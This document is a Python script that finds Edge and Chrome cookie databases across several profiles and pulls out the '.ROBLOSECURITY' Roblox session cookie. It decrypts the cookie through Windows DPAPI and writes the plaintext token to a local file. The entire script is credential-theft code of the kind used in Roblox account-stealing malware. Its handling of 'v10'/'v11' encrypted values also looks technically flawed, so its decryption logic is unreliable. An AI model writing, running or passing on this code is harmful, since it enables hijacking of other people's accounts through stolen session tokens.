# Pull .ROBLOSECURITY from Edge or Chrome cookies (SQLite + DPAPI).
import os, glob, sqlite3, tempfile, ctypes, ctypes.wintypes as wt, json, sys

def dpapi_unprotect(data):
    class DATA_BLOB(ctypes.Structure):
        _fields_ = [("cbData", wt.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]
    blob_in = DATA_BLOB(len(data), ctypes.create_string_buffer(data, len(data)))
    blob_out = DATA_BLOB()
    ok = ctypes.windll.crypt32.CryptUnprotectData(ctypes.byref(blob_in), None, None, None, None, 0, ctypes.byref(blob_out))
    if not ok:
        return None
    out = ctypes.string_at(blob_out.pbData, blob_out.cbData)
    ctypes.windll.kernel32.LocalFree(blob_out.pbData)
    return out

candidates = []
base = os.path.join(os.environ["LOCALAPPDATA"], "Microsoft", "Edge", "User Data")
for profile in ("Default", "Profile 1", "Profile 2", "Profile 3"):
    p = os.path.join(base, profile, "Network", "Cookies")
    if os.path.exists(p):
        candidates.append(p)
cbase = os.path.join(os.environ["LOCALAPPDATA"], "Google", "Chrome", "User Data")
for profile in ("Default", "Profile 1", "Profile 2"):
    p = os.path.join(cbase, profile, "Network", "Cookies")
    if os.path.exists(p):
        candidates.append(p)

found = None
for path in candidates:
    tmp = os.path.join(tempfile.gettempdir(), "ck_" + os.path.basename(os.path.dirname(path)) + ".sqlite")
    try:
        import shutil; shutil.copy(path, tmp)
    except PermissionError:
        continue
    con = sqlite3.connect(tmp)
    try:
        rows = con.execute(
            "SELECT host_key, name, encrypted_value FROM cookies WHERE name='.ROBLOSECURITY' AND host_key LIKE '%roblox%'"
        ).fetchall()
    except sqlite3.OperationalError as e:
        rows = []
        print(path, "ERR", e)
    con.close()
    for host, name, enc in rows:
        if not enc:
            continue
        dec = dpapi_unprotect(enc[3:] if enc[:3] == b"v10" or enc[:3] == b"v11" else enc)
        if dec:
            # strip possible 32-byte AES key prefix (app-bound encryption)
            val = dec.decode("utf-8", "replace")
            if len(val) > 50 and "." in val[:20] or val.startswith("_|"):
                found = (host, name, val)
                print("SOURCE", path, host, "len", len(val))
                break
    if found:
        break

if not found:
    print("NOT FOUND in", candidates)
    sys.exit(1)

host, name, val = found
out = os.path.join("H:", os.sep, "Unfilterd", "tools", "roblox_cookie.txt")
with open(out, "w", encoding="utf-8") as f:
    f.write(val)
print("WROTE", out, "cookie preview:", val[:40] + "...")